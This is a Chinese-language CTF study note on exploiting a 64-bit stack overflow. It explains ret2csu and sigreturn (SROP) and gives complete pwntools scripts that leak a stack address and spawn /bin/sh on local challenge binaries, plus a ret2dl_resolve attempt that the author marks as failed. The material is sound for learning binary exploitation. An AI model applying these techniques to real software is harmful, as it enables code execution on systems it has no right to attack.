
# 先看第一种方法，csu_init

这道题有gadgets，可以先考虑一下常规的csu_init

![Pasted image 20260825172716.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260825172716.png>)

而且还是64位的execve的59的rax，说明考虑 syscall。

看了一下只有rdi和rsi的pop，考虑 csu_init

![Pasted image 20260825172945.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260825172945.png>)

![Pasted image 20260825172954.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20260825172954.png>)

这里直接把/bin/sh写在buf上，然后通过泄露其中的一个地址（利用puts不会遇到\x00才截断的原理能读取到rbp之后的地址），然后调试得出距离buf数组的偏移（在系统调用read的时候查看buf参数的地址即可）

接着，用pop_rax作为r12的值，这样既不会污染栈空间，也能再次确保rax值没被覆盖



# 接着看 sigreturn，

## sigreturn 利用原理

### 什么是 sigreturn

`sigreturn` 是 Linux 内核提供的一个系统调用（号 0xf），用于从**信号处理函数**返回用户态。当进程收到信号时，内核会暂停当前执行流，保存所有寄存器状态到栈上（形成一个 `sigcontext` 结构），然后跳转到信号处理函数。处理完成后，通过 `sigreturn` 恢复之前保存的寄存器状态，让进程继续执行。

### 利用核心思路

攻击者通过构造伪造的 `sigcontext` 结构，让 `sigreturn` 恢复时**将所有寄存器设置为攻击者想要的值**，从而实现任意代码执行或系统调用。

### 利用流程

1. **触发异常或信号**
    
    - 通过某些方式让内核向进程发送信号（如非法指令、段错误等）
        
    - 或主动调用 `rt_sigreturn` 系统调用
        
2. **劫持执行流到 sigreturn**
    
    - 通过栈溢出、UAF 等漏洞，将返回地址覆盖为 `sigreturn` 的 gadget
        
    - 通常是 `mov eax, 0xf; syscall` 或 `pop rax; syscall` 等
        
3. **伪造 sigcontext 结构**
    
    - 在栈上布局伪造的 `sigcontext` 结构
        
    - 关键字段：`rax, rbx, rcx, rdx, rsi, rdi, rbp, rsp, rip, rflags` 等
        
    - 将 `rip` 设为 shellcode 地址或系统调用号
        
    - 将 `rdi/rsi/rdx` 设为 `execve` 所需参数
        
4. **执行 sigreturn**
    
    - CPU 恢复所有寄存器，跳转到伪造的 `rip`





# csu_init

```python
from pwn import *
from LibcSearcher import *

# context.arch = 'i386'
context.arch='amd64'
context.os = 'linux'
context.log_level = 'debug'

p=process('./d')
e = ELF('./d')

main_addr = e.symbols['main']
csu_end = 0x040059A
csu_front = 0x0400580
ret_addr = 0x004003a9
rax_59_ret = 0x04004E2
syscall = 0x0400517

payload = b'/bin/sh\x00' + b'A'*0x8 + p64(main_addr)
p.sendline(payload)
p.recv(0x20)
stack_addr = u64(p.recv(8))
print('stack_addr-->' + hex(stack_addr))

binsh_addr = stack_addr - 0x138
rax_59 = binsh_addr + 0x10
pop_rdi = 0x04005a3

payload = b'/bin/sh\x00' + b'A'*0x8 + p64(rax_59_ret) + p64(csu_end)
payload += p64(0) + p64(1) + p64(rax_59) + p64(0) + p64(0) + p64(0)
payload += p64(csu_front)
payload += b'a'*0x38
payload += p64(pop_rdi)
payload += p64(binsh_addr)
payload += p64(syscall)
p.sendline(payload)

p.interactive()

```




# sigreturn

```python
from pwn import *
from LibcSearcher import *

# context.arch = 'i386'
context.arch='amd64'
context.os = 'linux'
context.log_level = 'debug'

p=process('./d')
e = ELF('./d')

vuln_addr = 0x4004ED

payload = b'/bin/sh\x00' + b"A"*8 + p64(vuln_addr)

p.send(payload)

offset = 0x118

leak = u64(p.recv()[32:40])

binsh = leak - offset
syscall = 0x400517

frame = SigreturnFrame()  
frame.rax = constants.SYS_execve # 当然也可以直接写59
frame.rdi = binsh  
frame.rsi = 0  
frame.rdx = 0  
frame.rip = syscall

mov_15_to_rax = 0x4004DA

payload = b"/bin/sh\x00".ljust(0x10,b'A') + p64(mov_15_to_rax) + p64(syscall) + bytes(frame)

p.send(payload)


p.interactive()

```



# 想尝试ret2dl_resolve，但没成功

```python
from pwn import *

context.log_level = 'debug'
context.arch = 'amd64'
context.os = 'linux'

p = process('./test')
e = ELF('./test')
gdb.attach(p)
PLT0 = e.get_section_by_name('.plt').header.sh_addr

vuln_f_addr=0x4004F1
rbp=0x0000000000400440
payload=cyclic(0x10)+p64(vuln_f_addr) # write at save_bss
p.sendline(payload)  # write payload 
leak=u64(p.recvuntil(b'\x7f')[-6:].ljust(8,b'\x00'))
log.success(f'leak -> {hex(leak)}')
input_addr_sec=leak-0x140
log.success(f'the_second -> {hex(input_addr_sec)}')
dlresolve = Ret2dlresolvePayload(
    e, symbol="system",
    args=["/bin/sh"],
    data_addr=input_addr_sec
)
log.success(f'payload -> {dlresolve.payload}')

rdi=0x00000000004005a3
payload=cyclic(0x10)+p64(rdi)+p64(input_addr_sec+0x30+dlresolve.payload.find(b"/bin/sh"))
payload+=p64(PLT0)+p64(dlresolve.reloc_index)+dlresolve.payload
assert len(payload)<=0x400
p.sendline(payload)

p.interactive()
```